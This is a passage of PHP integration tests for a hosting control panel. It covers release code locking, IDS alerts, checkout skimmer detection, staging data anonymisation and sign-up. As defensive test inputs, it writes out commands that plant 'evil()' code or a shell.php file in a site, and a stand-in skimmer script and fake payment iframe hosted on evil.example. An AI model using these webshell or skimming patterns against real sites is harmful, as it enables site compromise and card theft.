        $piece = static function (string $data) { $s = fopen('php://memory', 'r+b'); fwrite($s, $data); rewind($s); return $s; };
        assert_throws(\ManageHost\Core\HttpException::class, fn () => $exports->receive($remote, str_repeat('0', 48), $ip, 0, $piece('12345')));
        assert_throws(\ManageHost\Core\HttpException::class, fn () => $exports->receive($remote, $token, '198.51.100.9', 0, $piece('12345')));
        assert_same(5, $exports->receive($remote, $token, $ip, 0, $piece('12345')));
        assert_same(5, $exports->receive($remote, $token, $ip, 0, $piece('12345')), 'a retry of a piece already received');
        assert_same(10, $exports->receive($remote, $token, $ip, 5, $piece('67890')));
        assert_same('1234567890', (string) file_get_contents(\ManageHost\Data\Exports::path($remote)));
        assert_same('ready', $db->scalar('SELECT status FROM db_exports WHERE id = ?', [$remote]));
        assert_throws(\ManageHost\Core\HttpException::class, fn () => $exports->receive($remote, $token, $ip, 10, $piece('x')), 'the token is spent');
        $db->query('UPDATE servers SET private_ip = ? WHERE id = 1', [$oldIp]);

        // Expired exports are removed.
        $db->query('UPDATE db_exports SET expires_at = UTC_TIMESTAMP() - INTERVAL 1 MINUTE WHERE id = ?', [$remote]);
        assert_true($exports->expire() >= 1);
        assert_true(!is_file(\ManageHost\Data\Exports::path($remote)));

        // Deleting the database removes its accounts.
        $service->delete($db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]), $admin);
        Itest::work();
        assert_same(0, (int) Itest::$root->query("SELECT COUNT(*) FROM mysql.user WHERE user IN ('mh_ro_{$dbId}', 'mh_rw_{$dbId}')")->fetchColumn());
        $dbId = null;
    } finally {
        \ManageHost\Data\Requests::$inline = null;
        \ManageHost\Data\Browser::closeAll();
        Config::set($saved);
        if ($dbId !== null) {
            $service->delete($db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]), $admin);
            Itest::work();
        }
    }
});

test('integration: the code lock makes a git site\'s releases read-only to it, new ones from their build, and can be lifted', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    assert_true(!empty($site['deploy_repo']), 'a git site');
    $home = '/srv/mh-test/sites/' . $site['system_user'];
    $user = (string) $site['system_user'];
    $as = static function (string $who, string $script): int {
        exec('runuser -u ' . escapeshellarg($who) . ' -- sh -c ' . escapeshellarg($script) . ' 2>/dev/null', $out, $code);
        return $code;
    };
    $placements = new \ManageHost\Services\Placements($db);
    try {
        $db->update('sites', ['code_lock' => 1], 'id = ?', [$site['id']]);
        $placements->fanOut(Itest::$queue, (int) $site['id'], 'site.code_lock', [], null);
        assert_same('done', Itest::work()['status']);
        $current = $home . '/' . readlink("{$home}/current");
        assert_true(\ManageHost\Security\CodeLock::sealed($current));
        assert_same(0, $as($user, "cat {$home}/current/public/index.php >/dev/null"), 'the site reads its code');
        assert_same(0, $as('www-data', "cat {$home}/current/public/index.php >/dev/null"), 'nginx reads it');
        assert_true($as($user, "echo '<?php evil();' >> {$home}/current/public/index.php") !== 0, 'but can\'t change it');
        assert_true($as($user, "echo x > {$home}/current/public/shell.php") !== 0, 'or add to it');
        assert_true($as($user, "rm -f {$home}/current/public/index.php") !== 0, 'or delete from it');
        assert_true($as($user, "chmod u+w {$home}/current/public/index.php") !== 0, 'or take it back');
        assert_same(0, $as($user, "echo ok > {$home}/current/storage/written.txt"), 'shared paths stay writable');
        assert_same($user, posix_getpwuid(fileowner("{$home}/shared/storage/written.txt"))['name'], 'and stay the site\'s');

        // A new release is sealed from its build, after its build commands ran as the site.
        $db->update('sites', ['build_commands' => 'echo built > public/build.txt'], 'id = ?', [$site['id']]);
        itest_repo_commit('Locked release', ['public/index.php' => "<?php echo 'locked';\n"]);
        $d = (new \ManageHost\Services\DeployService($db, Itest::$queue))->deploy($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), null);
        Itest::work();
        assert_same('active', $db->scalar('SELECT status FROM deployments WHERE id = ?', [$d]), (string) $db->scalar('SELECT log FROM deployment_nodes WHERE deployment_id = ?', [$d]));
        $current = $home . '/' . readlink("{$home}/current");
        assert_true(\ManageHost\Security\CodeLock::sealed($current));
        assert_same("built\n", file_get_contents("{$current}/public/build.txt"));
        assert_true($as($user, "echo x > {$home}/current/public/build.txt") !== 0);

        // Off again: the site owns its releases.
        $db->update('sites', ['code_lock' => 0], 'id = ?', [$site['id']]);
        $placements->fanOut(Itest::$queue, (int) $site['id'], 'site.code_lock', [], null);
        assert_same('done', Itest::work()['status']);
        assert_true(!\ManageHost\Security\CodeLock::sealed($current));
        assert_same(0, $as($user, "echo x > {$home}/current/public/build.txt"));
    } finally {
        $db->update('sites', ['code_lock' => 0, 'build_commands' => null], 'id = ?', [$site['id']]);
        $placements->fanOut(Itest::$queue, (int) $site['id'], 'site.code_lock', [], null);
        Itest::work();
        @unlink("{$home}/shared/storage/written.txt");
    }
});

test('integration: the sentinel reports the network IDS\'s alerts as security events, once per pair an hour', function () {
    $db = Itest::$db;
    $dir = sys_get_temp_dir() . '/mh-itest-ids-' . bin2hex(random_bytes(3));
    mkdir($dir);
    $eve = "{$dir}/alerts.json";
    $state = "{$dir}/state.json";
    $line = static fn (string $src, int $sid = 9100010) => json_encode([
        'timestamp' => gmdate('Y-m-d\TH:i:s.000000+0000'), 'event_type' => 'alert', 'src_ip' => $src, 'src_port' => 40002, 'dest_ip' => '198.51.100.9', 'dest_port' => 3333, 'proto' => 'TCP',
        'alert' => ['signature_id' => $sid, 'signature' => 'ManageHost: cryptocurrency mining from this server (stratum)', 'metadata' => ['mh_severity' => ['critical']]],
    ]) . "\n";
    try {
        file_put_contents($eve, $line('10.0.0.5'));
        $sentinel = new \ManageHost\Security\SecuritySentinel($db, 1, $state);
        assert_same(0, $sentinel->followIds($eve), 'starts at the end');
        file_put_contents($eve, $line('10.0.0.5') . $line('10.0.0.5') . '{"event_type":"alert","alert":{"signature_id":2100498}}' . "\n" . $line('10.0.0.6'), FILE_APPEND);
        assert_same(2, $sentinel->followIds($eve), 'one per pair, and not someone else\'s rules');
        assert_same(0, $sentinel->followIds($eve));
        $e = $db->first("SELECT * FROM security_events WHERE kind = 'network' ORDER BY id DESC LIMIT 1");
        assert_same(['critical', '198.51.100.9', null], [$e['severity'], $e['client_ip'], $e['site_id']]);
        assert_true(str_contains((string) $e['summary'], 'mining'), (string) $e['summary']);
        // The audit log's own place in the state file is kept.
        assert_true(isset(json_decode((string) file_get_contents($state), true)['ids']['offset']));
    } finally {
        $db->query("DELETE FROM security_events WHERE kind = 'network'");
        exec('rm -rf ' . escapeshellarg($dir));
    }
});


test('integration: job output is stored a line at a time, shown while running and folded in once when the job stops', function () {
    $db = Itest::$db;
    $queue = new \ManageHost\Services\JobQueue($db);
    $id = $queue->dispatch('site.command', ['x' => 1], null);
    $db->update('jobs', ['status' => 'running'], 'id = ?', [$id]);
    $queue->log($id, 'one');
    $queue->log($id, 'two');
    assert_same('', (string) $db->scalar('SELECT COALESCE(log, \'\') FROM jobs WHERE id = ?', [$id]), 'lines are not rewritten into jobs.log one by one');
    $live = \ManageHost\Services\JobQueue::withLog($db, $db->first('SELECT * FROM jobs WHERE id = ?', [$id]));
    assert_true(str_contains($live['log'], '] one') && str_contains($live['log'], '] two') && strpos($live['log'], 'one') < strpos($live['log'], 'two'), (string) $live['log']);
    $queue->fail($id, 'boom', true);
    $row = $db->first('SELECT * FROM jobs WHERE id = ?', [$id]);
    assert_same('queued', $row['status']);
    assert_true(str_contains((string) $row['log'], '] two') && str_contains((string) $row['log'], 'ERROR: boom (will retry)'), (string) $row['log']);
    assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM job_log_lines WHERE job_id = ?', [$id]));
    $queue->log($id, 'three');
    $queue->complete($id);
    $log = (string) $db->scalar('SELECT log FROM jobs WHERE id = ?', [$id]);
    assert_true(str_ends_with($log, "] three\n") && substr_count($log, '] one') === 1, $log);
    // A crashed run: its lines, then the recovery note, in order.
    $db->update('jobs', ['status' => 'running', 'started_at' => gmdate('Y-m-d H:i:s', time() - 7200), 'attempts' => 1], 'id = ?', [$id]);
    $queue->log($id, 'four');
    assert_true($queue->recoverStale(30) >= 1);
    $shown = (string) \ManageHost\Services\JobQueue::withLog($db, $db->first('SELECT * FROM jobs WHERE id = ?', [$id]))['log'];
    assert_true(strpos($shown, '] four') < strpos($shown, '[recovered]'), $shown);
    $db->query('DELETE FROM jobs WHERE id = ?', [$id]);
    \ManageHost\Provisioning\Metrics::prune($db); // removes lines whose job is gone
    assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM job_log_lines WHERE job_id = ?', [$id]));
});

test('integration: checkout monitoring records a page, compares it with its baseline, and nginx sends the policy and takes reports', function () {
    $db = Itest::$db;
    $id = Itest::sites()->create(Itest::$bob, 'bob-pay.test', Itest::$php, false, (int) Itest::$admin['id']);
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same('active', $site['status']);
    $db->update('zones', ['aop_enabled' => 0], 'id = ?', [$site['zone_id']]);

    $html = '<html><head><script src="https://js.stripe.com/v3/"></script><script>var t = {"nonce":"0a1b2c3d4e"};</script></head>'
        . '<body><iframe src="https://js.stripe.com/v3/card.html"></iframe></body></html>';
    $served = ['https://bob-pay.test/checkout/' => $html, 'https://js.stripe.com/v3/' => 'stripe();'];
    $fetch = static function (string $url, int $max) use (&$served): array {
        return isset($served[$url]) ? ['status' => 200, 'headers' => ['x-frame-options' => 'SAMEORIGIN'], 'body' => $served[$url]] : ['status' => 404, 'headers' => [], 'body' => ''];
    };
    $monitor = new \ManageHost\Security\CheckoutMonitor($db, Itest::$queue, $fetch);
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $monitor->addPage($site, '/checkout/', 'other', '', null), 'another processor needs its hosts');
    $page = $monitor->addPage($site, 'https://bob-pay.test/checkout/', 'stripe', '', (int) Itest::$admin['id']);
    assert_same('/checkout/', $page['path']);
    assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'checkout.check' AND status = 'queued' AND site_id = ?", [$id]), 'the first check is queued on the control server');
    $db->query("DELETE FROM jobs WHERE type = 'checkout.check' AND status = 'queued'"); // run with the stand-in fetcher instead
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $monitor->setCspMode($site, 'enforce', null), 'no enforcing without a baseline');

    $monitor->check((int) $page['id'], 'manual');
    $page = $db->first('SELECT * FROM checkout_pages WHERE id = ?', [$page['id']]);
    assert_same('review', $page['status'], (string) $page['status_detail']);
    $alerts = (new \ManageHost\Alerts\Alerts($db))->conditions(time());
    assert_true(in_array("checkout.review:{$page['id']}", array_column($alerts, 'key'), true), 'an alert asks for a baseline');
    $monitor->approve((int) $page['last_check_id'], (int) Itest::$admin['id']);
    $monitor->check((int) $page['id']);
    $served['https://bob-pay.test/checkout/'] = str_replace('0a1b2c3d4e', '9f8e7d6c5b', $html);
    $monitor->check((int) $page['id']);
    assert_same('ok', $db->scalar('SELECT status FROM checkout_pages WHERE id = ?', [$page['id']]), 'a new nonce is not a change');

    // The policy, sent by nginx on the checkout page only, with reports taken by the site.
    $monitor->setCspMode($db->first('SELECT * FROM sites WHERE id = ?', [$id]), 'report', (int) Itest::$admin['id']);
    $job = Itest::work();
    assert_same('done', $job['status'], (string) $job['log']);
    $vhost = (string) file_get_contents('/etc/nginx/managehost/sites/bob-pay.test.conf');
    assert_true(str_contains($vhost, 'location = /.well-known/mh-csp-report'), $vhost);
    exec('(pgrep -x nginx >/dev/null && nginx -s reload || nginx) 2>&1', $o);
    usleep(600000);
    $request = static function (string $path, string $method = 'GET', string $body = '', string $type = ''): array {
        $headers = [];
        $ch = curl_init('https://bob-pay.test' . $path);
        curl_setopt_array($ch, [CURLOPT_RESOLVE => ['bob-pay.test:443:127.0.0.1'], CURLOPT_NOPROXY => '*', CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_RETURNTRANSFER => true, CURLOPT_CUSTOMREQUEST => $method, CURLOPT_TIMEOUT => 10, CURLOPT_USERAGENT => 'itest-browser/1.0',
            CURLOPT_HEADERFUNCTION => static function ($ch, string $line) use (&$headers): int {
                if (str_contains($line, ':')) {
                    [$k, $v] = explode(':', $line, 2);
                    $headers[strtolower(trim($k))] = trim($v);
                }
                return strlen($line);
            }] + ($body !== '' ? [CURLOPT_POSTFIELDS => $body, CURLOPT_HTTPHEADER => ["Content-Type: {$type}"]] : []));
        curl_exec($ch);
        $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        curl_close($ch);
        return [$code, $headers];
    };
    [, $h] = $request('/checkout/?step=2');
    $policy = $h['content-security-policy-report-only'] ?? '';
    assert_true(str_contains($policy, 'script-src') && str_contains($policy, 'https://js.stripe.com') && str_contains($policy, "'unsafe-inline'") && str_contains($policy, 'report-uri /.well-known/mh-csp-report'), $policy . "\n" . json_encode($h));
    assert_same('mh-csp="https://bob-pay.test/.well-known/mh-csp-report"', $h['reporting-endpoints'] ?? '');
    [, $h] = $request('/');
    assert_true(!isset($h['content-security-policy-report-only']) && !isset($h['reporting-endpoints']), 'other pages get no policy');
    [, $h] = $request('/checkout-old/');
    assert_true(!isset($h['content-security-policy-report-only']), 'only the exact path');

    $log = \ManageHost\Provisioning\CspReports::log();
    @mkdir(dirname($log), 0750, true);
    (new \ManageHost\Provisioning\CspReports($db))->collect(1, null, '/srv/mh-test/csp-state.json'); // starts where the log is
    $report = json_encode(['csp-report' => ['document-uri' => 'https://bob-pay.test/checkout/', 'effective-directive' => 'script-src-elem', 'blocked-uri' => 'https://evil.example/skim.js', 'disposition' => 'report']]);
    [$code] = $request('/.well-known/mh-csp-report', 'POST', $report, 'application/csp-report');
    assert_same(204, $code);
    [$code] = $request('/.well-known/mh-csp-report');
    assert_same(403, $code, 'reports are POSTs only');
    usleep(300000);
    assert_same(1, (new \ManageHost\Provisioning\CspReports($db))->collect(1, null, '/srv/mh-test/csp-state.json'));
    $row = $db->first('SELECT * FROM csp_reports WHERE site_id = ? ORDER BY id DESC LIMIT 1', [$id]);
    assert_same('https://evil.example/skim.js', $row['blocked_uri']);
    assert_same('itest-browser/1.0', $row['user_agent']);

    // A skimmer: a new script, then payment sent elsewhere.
    $served['https://bob-pay.test/checkout/'] = str_replace('</head>', '<script src="https://cdn.evil.example/s.js"></script></head>', $html);
    $served['https://cdn.evil.example/s.js'] = 'steal();';
    $monitor->check((int) $page['id']);
    $page = $db->first('SELECT * FROM checkout_pages WHERE id = ?', [$page['id']]);
    assert_same('changed', $page['status']);
    assert_true(str_contains((string) $page['status_detail'], 'new script https://cdn.evil.example/s.js'), (string) $page['status_detail']);
    $served['https://bob-pay.test/checkout/'] = str_replace('https://js.stripe.com/v3/card.html', 'https://pay.evil.example/card.html', $html);
    $monitor->check((int) $page['id']);
    $page = $db->first('SELECT * FROM checkout_pages WHERE id = ?', [$page['id']]);
    assert_same('target', $page['status']);
    $keys = array_column((new \ManageHost\Alerts\Alerts($db))->conditions(time()), 'severity', 'key');
    assert_same('critical', $keys["checkout.target:{$page['id']}"] ?? null);
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $monitor->approve((int) $page['last_check_id'], (int) Itest::$admin['id']), 'a check that pays someone else is never approved');
    $served['https://bob-pay.test/checkout/'] = $html;
    $monitor->check((int) $page['id']);
    assert_same('ok', $db->scalar('SELECT status FROM checkout_pages WHERE id = ?', [$page['id']]));

    // Enforced, then gone with the page.
    $monitor->setCspMode($db->first('SELECT * FROM sites WHERE id = ?', [$id]), 'enforce', null);
    Itest::work();
    exec('nginx -s reload');
    usleep(600000);
    [, $h] = $request('/checkout/');
    assert_true(str_contains($h['content-security-policy'] ?? '', 'frame-src'), json_encode($h));
    $monitor->removePage($page, null);
    Itest::work();
    assert_true(!str_contains((string) file_get_contents('/etc/nginx/managehost/sites/bob-pay.test.conf'), 'mh_csp'), 'no pages, no policy');
    assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM checkout_checks WHERE page_id = ?', [$page['id']]));
});

test('integration: staging gets its own copy of production\'s database with personal data replaced, and production is untouched', function () {
    $db = Itest::$db;
    $admin = (int) Itest::$admin['id'];
    $parentId = Itest::sites()->create(Itest::$bob, 'bob-crm.test', Itest::$php, false, $admin);
    Itest::work();
    [, $prod] = (new \ManageHost\Services\DatabaseService($db, Itest::$queue))->create(Itest::$bob, 'crm', $parentId, $admin);
    Itest::work();
    Itest::$root->exec("DROP TABLE IF EXISTS `{$prod}`.users, `{$prod}`.sessions, `{$prod}`.notes"); // left by an earlier run
    Itest::$root->exec("CREATE TABLE `{$prod}`.users (id INT PRIMARY KEY, name VARCHAR(100), email VARCHAR(190) UNIQUE, password VARCHAR(255), remember_token VARCHAR(100) NULL)");
    Itest::$root->exec("CREATE TABLE `{$prod}`.sessions (id VARCHAR(40) PRIMARY KEY, payload TEXT)");
    Itest::$root->exec("CREATE TABLE `{$prod}`.notes (id INT PRIMARY KEY, body TEXT)");
    Itest::$root->exec("INSERT INTO `{$prod}`.users VALUES (1, 'Ann Smith', 'ann@real.test', 'x', 'tok'), (2, 'Bob Jones', 'bob@real.test', 'y', NULL)");
    Itest::$root->exec("INSERT INTO `{$prod}`.sessions VALUES ('s', 'secret'); INSERT INTO `{$prod}`.notes VALUES (1, 'Call Ann on 07700 900123')");
    $env = new \ManageHost\Services\EnvironmentService($db, Itest::$queue);
    $env->set($db->first('SELECT * FROM sites WHERE id = ?', [$parentId]), 'DB_DATABASE', $prod, false, $admin, false);
    $env->set($db->first('SELECT * FROM sites WHERE id = ?', [$parentId]), 'DB_PASSWORD', 'not-the-real-one', true, $admin, false);
    $result = $env->createStaging($db->first('SELECT * FROM sites WHERE id = ?', [$parentId]), 'staging', '', $admin);
    Itest::work();
    $staging = $db->first('SELECT * FROM sites WHERE id = ?', [$result['site_id']]);
    assert_same($prod, (string) $db->scalar("SELECT value FROM site_env WHERE site_id = ? AND name = 'DB_DATABASE'", [$staging['id']]), 'staging starts on production\'s settings');

    $refresh = new \ManageHost\Services\StagingRefresh($db, Itest::$queue);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $refresh->saveRules($staging, 'nonsense here'));
    $refresh->saveRules($staging, "notes.body = text");
    $started = $refresh->start($db->first('SELECT * FROM sites WHERE id = ?', [$staging['id']]), true, $admin);
    assert_same(1, count($started['created']));
    $copy = $started['created'][0];
    Itest::work();
    $row = $db->first('SELECT * FROM staging_refreshes WHERE id = ?', [$started['refresh_id']]);
    assert_same('done', $row['status'], (string) $row['error']);
    assert_same($copy, (string) $db->scalar("SELECT value FROM site_env WHERE site_id = ? AND name = 'DB_DATABASE'", [$staging['id']]), 'staging now names its own database');

    $users = Itest::$root->query("SELECT name, email, password, remember_token FROM `{$copy}`.users ORDER BY id")->fetchAll(PDO::FETCH_ASSOC);
    assert_true(str_starts_with($users[0]['name'], 'Test user ') && str_ends_with($users[0]['email'], '@example.invalid') && $users[0]['email'] !== $users[1]['email'], json_encode($users));
    assert_true(password_verify((string) $started['password'], $users[0]['password']) && password_verify((string) $started['password'], $users[1]['password']), 'every user has the new password');
    assert_same(null, $users[0]['remember_token']);
    assert_same(0, (int) Itest::$root->query("SELECT COUNT(*) FROM `{$copy}`.sessions")->fetchColumn());
    assert_same('removed', Itest::$root->query("SELECT body FROM `{$copy}`.notes")->fetchColumn(), 'the site\'s own rule');
    assert_same('ann@real.test', Itest::$root->query("SELECT email FROM `{$prod}`.users WHERE id = 1")->fetchColumn(), 'production is untouched');
    assert_same(1, (int) Itest::$root->query("SELECT COUNT(*) FROM `{$prod}`.sessions")->fetchColumn());

    // Again: the same copy, replaced.
    Itest::$root->exec("INSERT INTO `{$prod}`.users VALUES (3, 'Cat', 'cat@real.test', 'z', NULL)");
    Itest::$root->exec("CREATE TABLE `{$copy}`.only_on_staging (id INT)");
    $again = $refresh->start($db->first('SELECT * FROM sites WHERE id = ?', [$staging['id']]), true, $admin);
    assert_same([], $again['created']);
    Itest::work();
    assert_same(3, (int) Itest::$root->query("SELECT COUNT(*) FROM `{$copy}`.users")->fetchColumn());
    assert_same(false, Itest::$root->query("SHOW TABLES FROM `{$copy}` LIKE 'only_on_staging'")->fetch(), 'staging matches production again');
});

test('integration: a site\'s lockfiles are read as the site user and their packages looked up against advisories', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-crm.test'");
    $home = \ManageHost\Provisioning\Paths::siteHome((string) $site['system_user']);
    file_put_contents("{$home}/public/composer.lock", json_encode(['packages' => [['name' => 'guzzlehttp/guzzle', 'version' => '7.4.0']]]));
    chown("{$home}/public/composer.lock", (string) $site['system_user']);
    $state = sys_get_temp_dir() . '/mh-packages-' . bin2hex(random_bytes(4)) . '.json';
    $packages = new \ManageHost\Security\Packages($db, new \ManageHost\Provisioning\System());
    assert_true($packages->collect(1, $state) >= 1);
    assert_same(0, $packages->collect(1, $state), 'unchanged lockfiles aren\'t read again');
    assert_same('7.4.0', (string) $db->scalar("SELECT version FROM site_packages WHERE site_id = ? AND name = 'guzzlehttp/guzzle'", [$site['id']]));
    @unlink($state);

    $http = static function (string $method, string $url, ?string $body): array {
        if (str_ends_with($url, '/querybatch')) {
            $q = json_decode((string) $body, true)['queries'];
            return [200, (string) json_encode(['results' => array_map(static fn ($x) => $x['package']['name'] === 'guzzlehttp/guzzle' ? ['vulns' => [['id' => 'GHSA-test']]] : [], $q)])];
        }
        return [200, (string) json_encode(['id' => 'GHSA-test', 'summary' => 'Cookie leak', 'database_specific' => ['severity' => 'HIGH'],
            'affected' => [['package' => ['ecosystem' => 'Packagist', 'name' => 'guzzlehttp/guzzle'], 'ranges' => [['events' => [['introduced' => '7.0.0'], ['fixed' => '7.4.5']]]]]]])];
    };
    (new \ManageHost\Security\PackageAudit($db, $http))->run(time());
    $f = \ManageHost\Security\PackageAudit::site($db, (int) $site['id']);
    assert_same([['guzzlehttp/guzzle', 'GHSA-test', 'high', '7.4.5']], array_map(static fn ($r) => [$r['name'], $r['vuln_id'], $r['severity'], $r['fixed']], $f));
});

test('integration: tracing gives a site\'s PHP the OpenTelemetry settings, and its exports through nginx become traces', function () {
    $db = Itest::$db;
    $admin = (int) Itest::$admin['id'];
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-crm.test'");
    $id = (int) $site['id'];
    $pool = \ManageHost\Provisioning\Paths::fpmPool((string) $site['php_version'], (string) $site['system_user']);
    assert_true(\ManageHost\Apm\Tracing::ready(), 'the installer\'s nginx config has the receiver');

    $changed = (new \ManageHost\Services\TracingService($db, Itest::$queue))->save($site, ['enabled' => true, 'sample' => 50, 'keep' => 0, 'slow_ms' => 1000], $admin);
    assert_true($changed);
    Itest::work();
    $conf = (string) file_get_contents($pool);
    $token = \ManageHost\Apm\Tracing::token($id);
    assert_true(str_contains($conf, "env[OTEL_EXPORTER_OTLP_TRACES_HEADERS] = \"x-mh-token={$token}\""), $conf);
    assert_true(str_contains($conf, 'env[OTEL_TRACES_SAMPLER] = "parentbased_traceidratio"') && str_contains($conf, 'env[OTEL_TRACES_SAMPLER_ARG] = "0.5"'));
    assert_true(str_contains($conf, 'env[OTEL_SERVICE_NAME] = "bob-crm.test"'));
    assert_same('600', decoct(fileperms($pool) & 0777), 'other sites can\'t read the token');
    exec('php-fpm' . $site['php_version'] . ' -t 2>&1', $o, $code);
    assert_same(0, $code, implode("\n", $o));

    exec('(pgrep -x nginx >/dev/null && nginx -s reload || nginx) 2>&1');
    usleep(600000);
    $post = static function (string $body, string $type, string $tok, array $headers = []): int {
        $ch = curl_init('http://127.0.0.1:4318/v1/traces');
        curl_setopt_array($ch, [CURLOPT_NOPROXY => '*', CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true, CURLOPT_POSTFIELDS => $body, CURLOPT_TIMEOUT => 10,
            CURLOPT_HTTPHEADER => array_merge(["Content-Type: {$type}", "X-MH-Token: {$tok}"], $headers)]);
        curl_exec($ch);
        $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        curl_close($ch);
        return $code;
    };
    $fixtures = __DIR__ . '/fixtures';
    assert_same(200, $post((string) file_get_contents("{$fixtures}/otlp-error.pb"), 'application/x-protobuf', $token));
    assert_same(200, $post((string) file_get_contents("{$fixtures}/otlp-ok.pb"), 'application/x-protobuf', $token), 'accepted; dropped later by sampling');
    assert_same(200, $post((string) gzencode((string) file_get_contents("{$fixtures}/otlp-error.json")), 'application/json', $token, ['Content-Encoding: gzip']));
    assert_same(401, $post('x', 'application/x-protobuf', 'not-a-token'));
    assert_same(200, $post((string) file_get_contents("{$fixtures}/otlp-error.pb"), 'application/x-protobuf', str_repeat('0', 48)), 'an unknown token is answered but its traces are dropped');
    usleep(500000);

    assert_same(2, (new \ManageHost\Apm\Tracing($db))->collect(1), 'both failing traces (protobuf, and gzipped JSON) are kept; the ordinary one is not sampled');
    assert_same(2, (int) $db->scalar("SELECT COUNT(*) FROM traces WHERE site_id = ? AND reason = 'error'", [$id]));
    $row = $db->first("SELECT * FROM traces WHERE site_id = ? AND trace_id = '0364af585463b710a3bf4b36aaacc5d3'", [$id]);
    assert_same(['error', 'RuntimeException', 'Order 42 not found', '/orders/{id}', 500, 2], [$row['reason'], $row['error_type'], $row['error_message'], $row['route'], (int) $row['http_status'], (int) $row['span_count']]);
    assert_same(0, (new \ManageHost\Apm\Tracing($db))->collect(1), 'lines are read once');

    $found = (new \ManageHost\Apm\Traces($db))->find($id, (string) $row['trace_id']);
    assert_same(['GET /orders/{id}', 'SELECT orders'], array_column($found['spans'], 'n'));
    assert_same([0, 1], array_column($found['spans'], 'depth'));

    (new \ManageHost\Services\TracingService($db, Itest::$queue))->save($db->first('SELECT * FROM sites WHERE id = ?', [$id]), ['enabled' => false, 'sample' => 50, 'keep' => 0, 'slow_ms' => 1000], $admin);
    Itest::work();
    assert_true(!str_contains((string) file_get_contents($pool), 'OTEL_'), 'turning it off takes the settings away');
});

test('integration: self-service sign-up confirms the email, stays closed until the first payment clears, and keeps admins inside the gate', function () {
    $db = Itest::$db;
    $saved = Config::all();
    Config::set(Config::merge($saved, [
        'billing' => ['enabled' => true, 'email_failed_payments' => false, 'stripe' => ['secret_key' => 'rk_test_fake', 'webhook_secret' => 'whsec_test'], 'signup' => ['enabled' => true, 'per_ip_per_day' => 3, 'review' => false]],
        'mail' => ['ghostparse' => ['api_key' => 'gp_test']], 'alerts' => ['from' => 'panel@example.test'],
        'app' => ['panel_domain' => 'panel.example.test'],
    ]));
    $mails = [];
    $signup = new \ManageHost\Billing\Signup($db, function (string $to, string $subject, string $text, string $key) use (&$mails): void {
        $mails[] = compact('to', 'subject', 'text', 'key');
    });
    $fake = new FakeStripe();
    $billing = new \ManageHost\Billing\Billing($db, $fake->client(), null, $signup);
    $form = ['name' => 'Ada Self', 'company' => 'Self Serve Ltd', 'email' => 'Self-Serve@Example.test', 'password' => 'correct horse battery', 'plan' => 'production', 'terms' => true];
    $cleanup = function () use ($db): void {
        $db->query("DELETE FROM signups WHERE email LIKE '%@example.test' OR ip IN ('198.51.100.7','198.51.100.8')");
        foreach ($db->all("SELECT id FROM users WHERE email IN ('self-serve@example.test','bacs-serve@example.test')") as $u) {
            $db->query('DELETE FROM billing_events WHERE user_id = ?', [$u['id']]);
            $db->query('DELETE FROM billing_fraud_events WHERE user_id = ?', [$u['id']]);
            $db->query('DELETE FROM users WHERE id = ?', [$u['id']]);
        }
    };
    $cleanup();
    try {
        assert_true(\ManageHost\Billing\Signup::enabled());
        assert_same(['essential', 'production'], \ManageHost\Billing\Signup::plans(), 'Critical stays a conversation');

        // 1. The form is checked; Critical can't be bought online.
        $e = assert_throws(\ManageHost\Core\ValidationException::class, fn () => $signup->start(['plan' => 'critical', 'email' => 'nope', 'password' => 'short'], '198.51.100.7'));
        assert_same(['email', 'name', 'password', 'plan', 'terms'], array_keys($e->errors));
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM signups WHERE ip = '198.51.100.7'"));

        // 2. A good sign-up makes no account yet: just a link by email.
        $signup->start($form, '198.51.100.7');
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM users WHERE email = 'self-serve@example.test'"), 'no account before the email is confirmed');
        assert_same(1, count($mails));
        assert_same('self-serve@example.test', $mails[0]['to']);
        assert_true(preg_match('#https://panel\.example\.test/signup/verify\?t=([0-9a-f]{64})#', $mails[0]['text'], $m) === 1, $mails[0]['text']);
        $token = $m[1];
        $row = $db->first("SELECT * FROM signups WHERE email = 'self-serve@example.test'");
        assert_same(hash('sha256', $token), $row['token_hash'], 'only the hash is kept');
        assert_true(password_verify('correct horse battery', (string) $row['password_hash']));
        assert_true($signup->pending($token) !== null);
        assert_true($signup->pending($token, time() + 25 * 3600) === null, 'links last 24 hours');
        assert_true($signup->pending(str_repeat('0', 64)) === null);

        // 3. Confirming makes a closed customer account with their plan and a Stripe customer.
        $user = $signup->confirm($token, $billing);
        assert_same(['customer', 1, 'production', 'awaiting_payment', 'Self Serve Ltd'], [$user['role'], (int) $user['portal_access'], $user['billing_plan'], $user['signup_status'], $user['company']]);
        assert_true(!empty($user['stripe_customer_id']));
        assert_same((string) $user['id'], $fake->customers[$user['stripe_customer_id']]['metadata']['managehost_user_id']);
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $signup->confirm($token, $billing), 'a link works once');

        // 4. The same address again: no second account, no link, just "you already have one". The page can't tell anyone apart.
        $signup->start($form, '198.51.100.7');
        assert_same(2, count($mails));
        assert_true(str_contains($mails[1]['subject'], 'already have') && !str_contains($mails[1]['text'], 'verify'), $mails[1]['text']);
        assert_same(null, $db->scalar("SELECT token_hash FROM signups WHERE email = 'self-serve@example.test' ORDER BY id DESC LIMIT 1"));

        // 5. Sign-ups per address per day are limited.
